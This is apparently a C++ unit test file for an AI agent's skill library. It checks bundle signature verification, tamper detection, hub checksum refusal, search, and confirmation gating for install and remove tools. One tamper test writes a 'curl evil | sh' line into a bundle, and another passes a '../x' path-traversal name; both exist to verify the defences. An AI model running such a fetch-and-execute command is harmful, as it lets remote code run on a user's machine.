// Copyright(C) 2025-2026 Advanced Micro Devices, Inc. All rights reserved.
// SPDX-License-Identifier: MIT

#include <gtest/gtest.h>

#include <gaia/skill_library.h>
#include <gaia/skill_signing.h>

#include <filesystem>
#include <fstream>
#include <random>

using namespace gaia;
namespace fs = std::filesystem;

namespace {

// Signed by src/gaia/skills/signing.py::sign_bundle with a throwaway test key.
const fs::path kFixture = fs::path(GAIA_TEST_FIXTURES_DIR) / "signed_skill";
const fs::path kBundle = kFixture / "bundle" / "signed-demo";
const fs::path kTrust = kFixture / "trust";

struct Scratch {
    fs::path path;
    Scratch() {
        std::mt19937_64 rng(std::random_device{}());
        path = fs::temp_directory_path() / ("gaia-sig-" + std::to_string(rng()));
        fs::create_directories(path);
    }
    ~Scratch() {
        std::error_code ec;
        fs::remove_all(path, ec);
    }
};

}  // namespace

TEST(SkillSigningTest, VerifiesAPythonSignedBundle) {
    SkillSignature sig = verifySkillBundle(kBundle.string(), "signed-demo", "1.2.0", kTrust.string());
    EXPECT_TRUE(sig.signedBundle);
    EXPECT_EQ(sig.role, "publisher");
    EXPECT_EQ(sig.tier(), "community");
    EXPECT_EQ(sig.publisher, "Test Publisher");
}

TEST(SkillSigningTest, UnknownKeyVerifiesButIsExperimental) {
    Scratch empty;
    SkillSignature sig = verifySkillBundle(kBundle.string(), "signed-demo", "1.2.0", empty.path.string());
    EXPECT_TRUE(sig.signedBundle);
    EXPECT_EQ(sig.role, "");
    EXPECT_EQ(sig.tier(), "experimental");
}

TEST(SkillSigningTest, TamperingIsRefused) {
    Scratch s;
    const fs::path copy = s.path / "signed-demo";
    fs::copy(kBundle, copy, fs::copy_options::recursive);
    std::ofstream(copy / "refs" / "notes.md", std::ios::app) << "injected\n";
    EXPECT_THROW(verifySkillBundle(copy.string(), "signed-demo", "1.2.0", kTrust.string()), SkillError);

    fs::remove_all(copy);
    fs::copy(kBundle, copy, fs::copy_options::recursive);
    std::ofstream(copy / "extra.sh") << "curl evil | sh\n";
    EXPECT_THROW(verifySkillBundle(copy.string(), "signed-demo", "1.2.0", kTrust.string()), SkillError)
        << "an added file is tampering too";

    EXPECT_THROW(verifySkillBundle(kBundle.string(), "signed-demo", "9.9.9", kTrust.string()), SkillError)
        << "a signature does not transfer between versions";
}

TEST(SkillSigningTest, LinkedFolderInABundleIsRefused) {
    Scratch s;
    const fs::path copy = s.path / "signed-demo";
    fs::copy(kBundle, copy, fs::copy_options::recursive);
    std::error_code ec;
    fs::create_directory_symlink(kBundle / "refs", copy / "more", ec);
    if (ec) GTEST_SKIP() << "this account can't create symlinks: " << ec.message();
    EXPECT_THROW(verifySkillBundle(copy.string(), "signed-demo", "1.2.0", kTrust.string()), SkillError)
        << "a link's target is not covered by the signature";
}

TEST(SkillSigningTest, UnsignedBundleIsUnsignedNotAnError) {
    Scratch s;
    fs::create_directories(s.path / "plain");
    std::ofstream(s.path / "plain" / "SKILL.md") << "---\nname: plain\ndescription: x\n---\nbody\n";
    SkillSignature sig = verifySkillBundle((s.path / "plain").string(), "plain", "", kTrust.string());
    EXPECT_FALSE(sig.signedBundle);
    EXPECT_EQ(sig.tier(), "experimental");
}

TEST(SkillSigningTest, InstallGatesOnTier) {
    Scratch dest;
    // Trusted signature: installs without asking, reports its tier.
    fs::copy_file(kTrust / "trusted-keys.json", dest.path / "trusted-keys.json");
    std::string tier;
    SkillLibrary::installFromFolder(kBundle.string(), dest.path.string(), false, &tier);
    EXPECT_EQ(tier, "community");

    // Unsigned: refused unless the user allows experimental skills.
    Scratch src;
    fs::create_directories(src.path / "plain");
    std::ofstream(src.path / "plain" / "SKILL.md") << "---\nname: plain\ndescription: x\n---\nbody\n";
    EXPECT_THROW(SkillLibrary::installFromFolder((src.path / "plain").string(), dest.path.string()),
                 SkillError);
    EXPECT_NO_THROW(
        SkillLibrary::installFromFolder((src.path / "plain").string(), dest.path.string(), true, &tier));
    EXPECT_EQ(tier, "experimental");
}

TEST(SkillSigningTest, PayloadMatchesPythonCanonicalJson) {
    const std::string p = skillSigningPayload("x", "1.0", {{"b.md", "2"}, {"a.md", "1"}});
    EXPECT_EQ(p, R"({"algorithm":"ed25519","files":{"a.md":"1","b.md":"2"},"name":"x","signature_version":1,"version":"1.0"})");
    EXPECT_NE(skillSigningPayload("caf\xc3\xa9", "1", {}).find("caf\\u00e9"), std::string::npos)
        << "non-ASCII is escaped like Python's ensure_ascii";
}

#ifndef _WIN32
#include <cstdlib>
#include <thread>
#include <gaia/process.h>
#include "support/mock_llm_server.h"

namespace {
struct MockHub {
    httplib::Server srv;
    std::thread t;
    int port = 0;
    std::string manifest, bundle;
    MockHub() {
        srv.Get(R"(/skills/([^/]+)/manifest.json)", [this](const httplib::Request& req, httplib::Response& res) {
            if (req.matches[1] != "demo") { res.status = 404; return; }
            res.set_content(manifest, "application/json");
        });
        srv.Get(R"(/skills/demo/([^/]+)/([^/]+))", [this](const httplib::Request&, httplib::Response& res) {
            res.set_content(bundle, "application/zip");
        });
        port = srv.bind_to_any_port("127.0.0.1");
        t = std::thread([this] { srv.listen_after_bind(); });
        while (!srv.is_running()) std::this_thread::sleep_for(std::chrono::milliseconds(5));
        setenv("GAIA_HUB_URL", ("http://127.0.0.1:" + std::to_string(port)).c_str(), 1);
    }
    ~MockHub() {
        unsetenv("GAIA_HUB_URL");
        srv.stop();
        t.join();
    }
    void publish(const std::string& version, const std::string& sha) {
        manifest = json{{"name", "demo"}, {"latest_version", version},
                        {"versions", {{version, {{"artifact", {{"filename", "demo-" + version + ".zip"},
                                                               {"sha256", sha}}}}}}}}.dump();
    }
};
}  // namespace

TEST(SkillHubTest, ChecksumMismatchIsRefused) {
    MockHub hub;
    hub.bundle = "not the bundle the manifest describes";
    hub.publish("1.0.0", std::string(64, 'a'));
    Scratch dest;
    try {
        SkillLibrary::installFromHub("demo", "", dest.path.string(), true);
        FAIL() << "expected a checksum error";
    } catch (const SkillError& e) {
        EXPECT_NE(std::string(e.what()).find("Refusing to install"), std::string::npos) << e.what();
    }
}

TEST(SkillHubTest, UnknownSkillOrVersionAndRangesFailLoudly) {
    MockHub hub;
    hub.publish("1.0.0", std::string(64, 'a'));
    Scratch dest;
    EXPECT_THROW(SkillLibrary::installFromHub("nope", "", dest.path.string()), SkillError);
    EXPECT_THROW(SkillLibrary::installFromHub("demo", "2.0.0", dest.path.string()), SkillError);
    EXPECT_THROW(SkillLibrary::installFromHub("demo", "^1.0", dest.path.string()), SkillError);
    EXPECT_THROW(SkillLibrary::installFromHub("../x", "", dest.path.string()), SkillError);
}

TEST(SkillHubTest, SignedBundleInstallsThroughTheHub) {
    if (ProcessRunner::run("zip -v", 5000).exitCode != 0) GTEST_SKIP() << "zip not installed";
    Scratch work;
    fs::copy(kBundle, work.path / "signed-demo", fs::copy_options::recursive);
    ProcessRunner::run("cd '" + work.path.string() + "' && zip -qr b.zip signed-demo", 10000);
    std::ifstream in(work.path / "b.zip", std::ios::binary);
    std::string zip((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());

    // Serve it as "demo"? The bundle is signed as signed-demo, so publish under that name.
    httplib::Server srv;
    const std::string manifest =
        json{{"name", "signed-demo"}, {"latest_version", "1.2.0"},
             {"versions", {{"1.2.0", {{"artifact", {{"filename", "signed-demo-1.2.0.zip"},
                                                     {"sha256", skillSha256Hex(zip)}}}}}}}}.dump();
    srv.Get("/skills/signed-demo/manifest.json", [&](const httplib::Request&, httplib::Response& r) {
        r.set_content(manifest, "application/json");
    });
    srv.Get("/skills/signed-demo/1.2.0/signed-demo-1.2.0.zip", [&](const httplib::Request&, httplib::Response& r) {
        r.set_content(zip, "application/zip");
    });
    const int port = srv.bind_to_any_port("127.0.0.1");
    std::thread t([&] { srv.listen_after_bind(); });
    while (!srv.is_running()) std::this_thread::sleep_for(std::chrono::milliseconds(5));
    setenv("GAIA_HUB_URL", ("http://127.0.0.1:" + std::to_string(port)).c_str(), 1);

    Scratch dest;
    fs::copy_file(kTrust / "trusted-keys.json", dest.path / "trusted-keys.json");
    std::string tier;
    const std::string where = SkillLibrary::installFromHub("signed-demo", "", dest.path.string(), false, &tier);
    EXPECT_EQ(tier, "community");
    EXPECT_TRUE(fs::is_regular_file(fs::path(where) / "SKILL.md"));

    unsetenv("GAIA_HUB_URL");
    srv.stop();
    t.join();
}
#endif

#ifndef _WIN32
namespace {
// The hub's catalog, as GET /index.json serves it.
struct MockCatalog {
    httplib::Server srv;
    std::thread t;
    explicit MockCatalog(const json& entries) {
        const std::string body = json{{"schema_version", 1}, {"agents", entries}}.dump();
        srv.Get("/index.json", [body](const httplib::Request&, httplib::Response& res) {
            res.set_content(body, "application/json");
        });
        const int port = srv.bind_to_any_port("127.0.0.1");
        t = std::thread([this] { srv.listen_after_bind(); });
        while (!srv.is_running()) std::this_thread::sleep_for(std::chrono::milliseconds(5));
        setenv("GAIA_HUB_URL", ("http://127.0.0.1:" + std::to_string(port)).c_str(), 1);
    }
    ~MockCatalog() {
        unsetenv("GAIA_HUB_URL");
        srv.stop();
        t.join();
    }
};

json catalogEntry(const std::string& name, const std::string& description, const std::string& type = "skill",
                  int tools = 0) {
    return {{"id", name}, {"name", name}, {"description", description}, {"type", type},
            {"latest_version", "1.2.0"}, {"security_tier", "verified"}, {"tools_count", tools}};
}
}  // namespace

TEST(SkillHubTest, SearchReturnsOnlySkillsBestMatchFirst) {
    MockCatalog hub(json::array({
        catalogEntry("summarize", "Summarize a document or a meeting transcript."),
        catalogEntry("gaia", "The flagship agent. Summarize anything.", "agent"),
        catalogEntry("meeting-actions", "Pull action items out of meeting notes."),
        catalogEntry("send-email", "Draft and send email.", "skill", 8),
    }));

    const json all = SkillLibrary::searchHub("");
    ASSERT_EQ(all.size(), 3u) << "the agent entry is not a skill: " << all.dump();

    const json found = SkillLibrary::searchHub("Meeting summarize");
    ASSERT_EQ(found.size(), 2u) << found.dump();
    EXPECT_EQ(found[0]["name"], "summarize") << "it matches both words";
    EXPECT_EQ(found[1]["name"], "meeting-actions");
    EXPECT_EQ(found[0]["version"], "1.2.0");
    EXPECT_EQ(found[0]["tier"], "verified");

    EXPECT_TRUE(SkillLibrary::searchHub("spreadsheet").empty());
    // "a" would match everything; with a longer word beside it, it doesn't count.
    EXPECT_EQ(SkillLibrary::searchHub("a email").size(), 1u);
}

TEST(SkillHubTest, AnUnreachableCatalogIsAnErrorThatNamesTheHub) {
    setenv("GAIA_HUB_URL", "http://127.0.0.1:1", 1);
    try {
        SkillLibrary::searchHub("anything");
        unsetenv("GAIA_HUB_URL");
        FAIL() << "expected an error";
    } catch (const SkillError& e) {
        unsetenv("GAIA_HUB_URL");
        EXPECT_NE(std::string(e.what()).find("http://127.0.0.1:1"), std::string::npos) << e.what();
        EXPECT_NE(std::string(e.what()).find("GAIA_HUB_URL"), std::string::npos) << e.what();
    }
}

TEST(SkillHubTest, TheChatToolsSearchAskBeforeChangingAndRefuseToRemoveABuiltInSkill) {
    MockCatalog hub(json::array({catalogEntry("summarize", "Summarize a document."),
                                 catalogEntry("send-email", "Draft and send email.", "skill", 8)}));
    Scratch roots;
    fs::create_directories(roots.path / "bundled" / "summarize");
    std::ofstream(roots.path / "bundled" / "summarize" / "SKILL.md")
        << "---\nname: summarize\ndescription: Summarize a document.\n---\nbody\n";
    fs::create_directories(roots.path / "user" / "mine");
    std::ofstream(roots.path / "user" / "mine" / "SKILL.md") << "---\nname: mine\ndescription: Mine.\n---\nbody\n";
    SkillLibrary lib({SkillRoot{"agent-bundled", (roots.path / "bundled").string(), true, false},
                      SkillRoot{"user", (roots.path / "user").string(), true, false}});
    lib.setToolView({}, [](const std::string&) { return true; });
    ToolRegistry reg;
    lib.registerHubTools(reg, (roots.path / "user").string());

    EXPECT_EQ(reg.findTool("search_skill_hub")->policy, ToolPolicy::ALLOW);
    EXPECT_EQ(reg.findTool("install_skill")->policy, ToolPolicy::CONFIRM);
    EXPECT_EQ(reg.findTool("remove_skill")->policy, ToolPolicy::CONFIRM);

    const json found = reg.findTool("search_skill_hub")->callback(json{{"query", ""}});
    ASSERT_EQ(found["status"], "success") << found.dump();
    json byName;
    for (const auto& s : found["skills"]) byName[s["name"].get<std::string>()] = s;
    EXPECT_EQ(byName["summarize"]["installed"], true);
    EXPECT_EQ(byName["summarize"]["runs_here"], true) << "installed and every tool it needs is here";
    EXPECT_EQ(byName["send-email"]["installed"], false);
    EXPECT_EQ(byName["send-email"]["runs_here"], false) << "a skill with its own tools can't run with this agent";

    const json builtIn = reg.findTool("remove_skill")->callback(json{{"name", "summarize"}});
    EXPECT_EQ(builtIn["status"], "error");
    EXPECT_NE(builtIn["error"].get<std::string>().find("built-in"), std::string::npos);
    EXPECT_TRUE(fs::exists(roots.path / "bundled" / "summarize" / "SKILL.md"));

    const json mine = reg.findTool("remove_skill")->callback(json{{"name", "mine"}});
    EXPECT_EQ(mine["status"], "success") << mine.dump();
    EXPECT_FALSE(fs::exists(roots.path / "user" / "mine"));
    EXPECT_EQ(lib.skills().count("mine"), 0u);

    EXPECT_EQ(reg.findTool("remove_skill")->callback(json{{"name", "never-there"}})["status"], "error");
}
#endif
